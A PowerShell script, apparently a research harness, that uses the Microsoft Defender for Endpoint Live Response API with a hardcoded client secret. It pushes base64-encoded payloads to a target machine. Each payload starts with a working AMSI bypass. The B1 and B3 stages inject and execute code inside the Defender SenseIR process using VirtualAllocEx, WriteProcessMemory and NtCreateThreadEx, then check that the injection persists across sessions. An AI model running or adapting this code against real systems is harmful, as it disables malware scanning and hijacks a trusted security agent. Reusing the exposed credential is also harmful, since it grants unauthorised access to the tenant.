$tid="a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9"
$aid="38c8e1eb-13be-4d80-9310-728d782c1e37"
$sec="wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD"
$body=@{client_id=$aid;client_secret=$sec;scope="https://api.securitycenter.microsoft.com/.default";grant_type="client_credentials"}
$tok=(Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tid/oauth2/v2.0/token" -Method POST -Body $body).access_token
$h=@{Authorization="Bearer $tok";"Content-Type"="application/json"}
$base="https://api.securitycenter.microsoft.com"
$ws3="fb01df395eef8fd24a0c85ecfea2ad485a3a295d"

$amsi=@'
try{$a=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$a.GetFields([Reflection.BindingFlags]'NonPublic,Static')|?{$_.Name-like'*Context'};if($f){$f.SetValue($null,[IntPtr]::Zero);Write-Output "AMSI: patched"}}catch{Write-Output "AMSI: $_ (continuing)"}
'@

function Run-B64($testName, $code, $timeout=300){
    $b64=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
    Write-Host "`n=== $testName (B64: $([math]::Round($b64.Length/1024,1))KB) ==="
    $reqBody=@{Comment=$testName;Commands=@(@{type='RunScript';params=@(@{key='ScriptName';value='st3_b64exec.ps1'},@{key='Args';value=$b64})})}|ConvertTo-Json -Depth 10
    $action=$null
    for($r=0;$r -lt 5;$r++){
        try{
            $action=Invoke-RestMethod -Uri "$base/api/machines/$ws3/runliveresponse" -Method POST -Headers $h -Body $reqBody
            Write-Host "Submitted: id=$($action.id)"
            break
        }catch{
            $err=$_.ErrorDetails.Message
            Write-Host "Retry $($r+1): $err"
            if($err -match 'ActiveRequest'){Start-Sleep 30}else{Start-Sleep 10}
        }
    }
    if(-not $action){ Write-Host "FAILED to submit $testName"; return $null }
    $maxPoll=[math]::Ceiling($timeout/15)
    for($i=0;$i -lt $maxPoll;$i++){
        Start-Sleep 15
        try{
            $st=Invoke-RestMethod -Uri "$base/api/machineactions/$($action.id)" -Headers $h
            Write-Host "[$i] $($st.status)"
            if($st.status -match 'Succeeded|Failed'){
                try{
                    $dl=Invoke-RestMethod -Uri "$base/api/machineactions/$($action.id)/GetLiveResponseResultDownloadLink(index=0)" -Headers $h
                    $res=Invoke-RestMethod -Uri $dl.value
                    $out=$res.script_output
                    if(-not $out){$out=$res|Out-String}
                    Write-Host $out
                    return $out
                }catch{Write-Host "DL err: $_"; return $null}
            }
        }catch{Write-Host "[$i] poll err"}
    }
    Write-Host "TIMEOUT"; return $null
}

# ============================================================
# TEST B: SELF-PARENT INJECTION INTO SENSEIR + CROSS-SESSION VERIFY
# ============================================================
Write-Host "######################################################"
Write-Host "# TEST B: SELF-PARENT INJECTION INTO SENSEIR [ws3]"
Write-Host "######################################################"

# B1: Inject into SenseIR
$b1_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== B1: SESSION_1 — INJECT INTO SENSEIR ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"
$bootTime=(Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
Write-Output "BOOT: $bootTime"
$privEn=(whoami /priv 2>&1|Select-String 'Enabled'|Measure-Object).Count
Write-Output "PRIVS: $privEn"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")]public static extern int GetLastError();
[DllImport("kernel32.dll")]public static extern bool IsProcessInJob(IntPtr h,IntPtr j,out bool r);
[DllImport("kernel32.dll")]public static extern IntPtr GetCurrentProcess();
}
"@
Add-Type -TypeDefinition $sig
Write-Output "ADD_TYPE: OK"

# Check if we're in a job object
$inJob=$false
[B17]::IsProcessInJob([B17]::GetCurrentProcess(),[IntPtr]::Zero,[ref]$inJob)|Out-Null
Write-Output "IN_JOB: $inJob"

# SenseIR parent probe
Write-Output "`n--- PARENT_PROBE ---"
foreach($m in @(@{N='ALL_ACCESS';V=[uint32]0x1FFFFF},@{N='SUSPEND_TERM';V=[uint32]0x801},@{N='QUERY_LIMITED';V=[uint32]0x1000})){
    $hh=[B17]::OpenProcess($m.V,$false,$ppid);$ok=$hh-ne[IntPtr]::Zero
    Write-Output "  SENSEIR.$($m.N): $(if($ok){'OK'}else{'DENIED'})"
    if($ok){[B17]::CloseHandle($hh)|Out-Null}
}

# INJECT INTO SENSEIR
$targetPid=$ppid; $method='SENSEIR_PARENT'
Write-Output "`n--- INJECT: SenseIR PID=$ppid ---"

$allocAddr=0
$hProc=[B17]::OpenProcess([uint32]0x1F0FFF,$false,$ppid)
$oErr=[B17]::GetLastError()
Write-Output "OPEN: h=$hProc err=$oErr"

if($hProc-ne[IntPtr]::Zero){
    $alloc=[B17]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
    Write-Output "ALLOC: $alloc"
    if($alloc-ne[IntPtr]::Zero){
        # NOP sled + I17 marker (0x49,0x31,0x37) + RET
        $sc=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc[$i]=0x90}
        $sc[60]=0x49;$sc[61]=0x31;$sc[62]=0x37;$sc[63]=0xC3
        $w=[IntPtr]::Zero
        $wOk=[B17]::WriteProcessMemory($hProc,$alloc,$sc,[uint32]64,[ref]$w)
        Write-Output "WRITE: ok=$wOk"
        # Read back verify
        $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
        [B17]::ReadProcessMemory($hProc,$alloc,$rb,[uint32]64,[ref]$rr)|Out-Null
        $match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
        Write-Output "VERIFY: match=$match bytes=$($rb[60]).$($rb[61]).$($rb[62])"
        # Change to RX and execute
        $oldP=[uint32]0
        [B17]::VirtualProtectEx($hProc,$alloc,[uint32]4096,[uint32]0x20,[ref]$oldP)|Out-Null
        $ntTh=[IntPtr]::Zero
        $ntSt=[B17]::NtCreateThreadEx([ref]$ntTh,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
        Write-Output "NTCRT: status=0x$($ntSt.ToString('X8')) thread=$ntTh"
        if($ntTh-ne[IntPtr]::Zero){
            $wait=[B17]::WaitForSingleObject($ntTh,[uint32]5000)
            Write-Output "WAIT: $wait (0=OK)"
            [B17]::CloseHandle($ntTh)|Out-Null
        }
        $allocAddr=$alloc.ToInt64()
        Write-Output "INJECT_OK: alloc=$allocAddr"
    } else { Write-Output "ALLOC_FAIL: err=$([B17]::GetLastError())" }
    [B17]::CloseHandle($hProc)|Out-Null
} else { Write-Output "OPEN_FAIL: PPL may block" }

# Save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{session=1;target_pid=$targetPid;alloc_addr=$allocAddr;method=$method;my_pid=$PID;parent_pid=$ppid;boot_time=$bootTime}|ConvertTo-Json|Set-Content "$outDir\i17d_state.json" -Force
New-Item -Path 'HKLM:\SOFTWARE\iter17d' -Force|Out-Null
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d' -Name 'target_pid' -Value $targetPid -Force
Set-ItemProperty 'HKLM:\SOFTWARE\iter17d' -Name 'alloc_addr' -Value $allocAddr -Force
Write-Output "`nSTATE: target=$targetPid method=$method alloc=$allocAddr"
Write-Output "*** B1_DONE ***"
'@

$b1Result = Run-B64 -testName 'B1_INJECT' -code $b1_code
if(-not $b1Result){ Write-Host "B1 FAILED"; exit 1 }

# B2: Session gap — 45s for LR session to end
Write-Host "`n--- SESSION GAP: 45s ---"
Start-Sleep 45

# B3: Session 2 — verify injection survived + reuse
$b3_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== B3: SESSION_2 — VERIFY + REUSE ==="
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
$parent=Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$ppid=$parent.ParentProcessId
$pp=Get-Process -Id $ppid -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$ppid"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17V{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
[DllImport("kernel32.dll")]public static extern bool WriteProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr w);
[DllImport("kernel32.dll")]public static extern bool VirtualProtectEx(IntPtr h,IntPtr a,uint s,uint n,out uint o);
[DllImport("ntdll.dll")]public static extern int NtCreateThreadEx(out IntPtr t,int ac,IntPtr oa,IntPtr ph,IntPtr sa,IntPtr ar,bool su,uint s0,uint sC,uint sR,IntPtr al);
[DllImport("kernel32.dll")]public static extern uint WaitForSingleObject(IntPtr h,uint ms);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_state.json"
Write-Output "STATE_FILE: $(Test-Path $stateFile)"

if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "S1: target=$($st.target_pid) method=$($st.method) alloc=$($st.alloc_addr)"
    Write-Output "S1_PID=$($st.my_pid) S2_PID=$PID (new_session=$(($st.my_pid-ne$PID)))"

    # SenseIR should be same PID across sessions (it persists)
    $sameSenseIR=($st.target_pid-eq$ppid)
    Write-Output "SAME_SENSEIR: $sameSenseIR (S1=$($st.target_pid) S2_parent=$ppid)"

    $alive=$false
    if($st.target_pid-gt 0){try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}}
    Write-Output "TARGET_ALIVE: $alive"

    if($alive){
        $hProc=[B17V]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        Write-Output "REOPEN: h=$hProc"
        if($hProc-ne[IntPtr]::Zero){
            # Read S1 marker from SenseIR memory
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [B17V]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1Match=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MARKER: $s1Match bytes=$($rb[60]).$($rb[61]).$($rb[62])"
            Write-Output "INJECTION_SURVIVED_SESSION: $s1Match"

            # REUSE: new alloc + marker + CRT in same SenseIR
            Write-Output "`n--- REUSE: new alloc in SenseIR ---"
            $sc2=[byte[]]::new(64);for($i=0;$i-lt60;$i++){$sc2[$i]=0x90}
            $sc2[60]=0x53;$sc2[61]=0x32;$sc2[62]=0x49;$sc2[63]=0xC3  # S2I marker
            $alloc2=[B17V]::VirtualAllocEx($hProc,[IntPtr]::Zero,[uint32]4096,[uint32]0x3000,[uint32]0x04)
            Write-Output "S2_ALLOC: $alloc2"
            $w2=[IntPtr]::Zero
            [B17V]::WriteProcessMemory($hProc,$alloc2,$sc2,[uint32]64,[ref]$w2)|Out-Null
            $oldP2=[uint32]0
            [B17V]::VirtualProtectEx($hProc,$alloc2,[uint32]4096,[uint32]0x20,[ref]$oldP2)|Out-Null
            $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
            [B17V]::ReadProcessMemory($hProc,$alloc2,$rb2,[uint32]64,[ref]$rr2)|Out-Null
            Write-Output "S2_VERIFY: $($rb2[60]).$($rb2[61]).$($rb2[62])"
            $ntTh2=[IntPtr]::Zero
            $ntSt2=[B17V]::NtCreateThreadEx([ref]$ntTh2,[int]0x1FFFFF,[IntPtr]::Zero,$hProc,$alloc2,[IntPtr]::Zero,$false,[uint32]0,[uint32]0,[uint32]0,[IntPtr]::Zero)
            Write-Output "S2_NTCRT: status=0x$($ntSt2.ToString('X8')) thread=$ntTh2"
            if($ntTh2-ne[IntPtr]::Zero){
                [B17V]::WaitForSingleObject($ntTh2,[uint32]5000)|Out-Null
                [B17V]::CloseHandle($ntTh2)|Out-Null
                Write-Output "REUSE_EXECUTE: OK"
            }
            [B17V]::CloseHandle($hProc)|Out-Null

            $st|Add-Member -NotePropertyName 'session' -NotePropertyValue 2 -Force
            $st|Add-Member -NotePropertyName 's2_pid' -NotePropertyValue $PID -Force
            $st|Add-Member -NotePropertyName 's2_parent' -NotePropertyValue $ppid -Force
            if($alloc2-ne[IntPtr]::Zero){$st|Add-Member -NotePropertyName 's2_alloc' -NotePropertyValue $alloc2.ToInt64() -Force}
            $st|ConvertTo-Json|Set-Content $stateFile -Force
        }
    } else { Write-Output "TARGET_DIED: injection DID NOT survive session gap" }
} else { Write-Output "NO STATE FILE" }
Write-Output "*** B3_DONE ***"
'@

$b3Result = Run-B64 -testName 'B3_VERIFY' -code $b3_code
if(-not $b3Result){ Write-Host "B3 FAILED"; exit 1 }

# B4: Session gap 2
Write-Host "`n--- SESSION GAP 2: 45s ---"
Start-Sleep 45

# B5: Session 3 — final verify + cleanup
$b5_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== B5: SESSION_3 — FINAL VERIFY + CLEANUP ==="
Write-Output "PID=$PID HOST=$(hostname)"

$sig=@"
using System;using System.Runtime.InteropServices;
public class B17F{
[DllImport("kernel32.dll",SetLastError=true)]public static extern IntPtr OpenProcess(uint a,bool b,int c);
[DllImport("kernel32.dll")]public static extern bool ReadProcessMemory(IntPtr h,IntPtr b,byte[] d,uint s,out IntPtr r);
[DllImport("kernel32.dll")]public static extern bool VirtualFreeEx(IntPtr h,IntPtr a,uint s,uint t);
[DllImport("kernel32.dll")]public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sig

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stateFile="$outDir\i17d_state.json"
if(Test-Path $stateFile){
    $st=Get-Content $stateFile -Raw|ConvertFrom-Json
    Write-Output "METHOD: $($st.method) SESSIONS: $($st.session)"
    Write-Output "PIDS: S1=$($st.my_pid) S2=$($st.s2_pid) S3=$PID"

    $alive=$false
    if($st.target_pid-gt 0){try{Get-Process -Id $st.target_pid -EA Stop|Out-Null;$alive=$true}catch{}}
    Write-Output "TARGET_ALIVE_S3: $alive (survived $($st.session) session gaps)"

    if($alive){
        $hProc=[B17F]::OpenProcess([uint32]0x1F0FFF,$false,[int]$st.target_pid)
        if($hProc-ne[IntPtr]::Zero){
            # Verify S1 marker still there
            $rb=[byte[]]::new(64);$rr=[IntPtr]::Zero
            [B17F]::ReadProcessMemory($hProc,[IntPtr]$st.alloc_addr,$rb,[uint32]64,[ref]$rr)|Out-Null
            $s1ok=($rb[60]-eq 0x49)-and($rb[61]-eq 0x31)-and($rb[62]-eq 0x37)
            Write-Output "S1_MARKER: $s1ok bytes=$($rb[60]).$($rb[61]).$($rb[62])"
            # Verify S2 marker
            if($st.s2_alloc -and $st.s2_alloc -gt 0){
                $rb2=[byte[]]::new(64);$rr2=[IntPtr]::Zero
                [B17F]::ReadProcessMemory($hProc,[IntPtr]$st.s2_alloc,$rb2,[uint32]64,[ref]$rr2)|Out-Null
                $s2ok=($rb2[60]-eq 0x53)-and($rb2[61]-eq 0x32)-and($rb2[62]-eq 0x49)
                Write-Output "S2_MARKER: $s2ok bytes=$($rb2[60]).$($rb2[61]).$($rb2[62])"
            }
            Write-Output "SURVIVED_3_SESSIONS: $($s1ok)"

            # Cleanup: free allocations (NOT TerminateProcess — SenseIR is our parent!)
            if($st.alloc_addr-gt 0){[B17F]::VirtualFreeEx($hProc,[IntPtr]$st.alloc_addr,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S1: done"}
            if($st.s2_alloc-and$st.s2_alloc-gt 0){[B17F]::VirtualFreeEx($hProc,[IntPtr]$st.s2_alloc,[uint32]0,[uint32]0x8000)|Out-Null;Write-Output "FREE_S2: done"}
            Write-Output "CLEANUP: allocations freed, SenseIR alive"
            [B17F]::CloseHandle($hProc)|Out-Null
        }
    } else { Write-Output "TARGET_DIED_BEFORE_S3" }
    Remove-Item $stateFile -Force -EA SilentlyContinue
}
try{Remove-Item 'HKLM:\SOFTWARE\iter17d' -Recurse -Force -EA SilentlyContinue;Write-Output "REG: cleaned"}catch{}
Write-Output "*** B5_DONE ***"
'@

$b5Result = Run-B64 -testName 'B5_CLEANUP' -code $b5_code

# Summary
Write-Host "`n================================================================"
Write-Host "     TEST B SUMMARY: SELF-PARENT SENSEIR INJECTION"
Write-Host "================================================================"
if($b1Result -match 'INJECT_OK'){ Write-Host "B1 (Inject):   INJECTED into SenseIR" } else { Write-Host "B1 (Inject):   CHECK OUTPUT" }
if($b3Result -match 'INJECTION_SURVIVED_SESSION: True'){ Write-Host "B3 (Verify):   SURVIVED session gap, REUSED" } else { Write-Host "B3 (Verify):   CHECK OUTPUT" }
if($b5Result -match 'SURVIVED_3_SESSIONS: True'){ Write-Host "B5 (Final):    SURVIVED 3 sessions" } else { Write-Host "B5 (Final):    CHECK OUTPUT" }
Write-Host "================================================================"
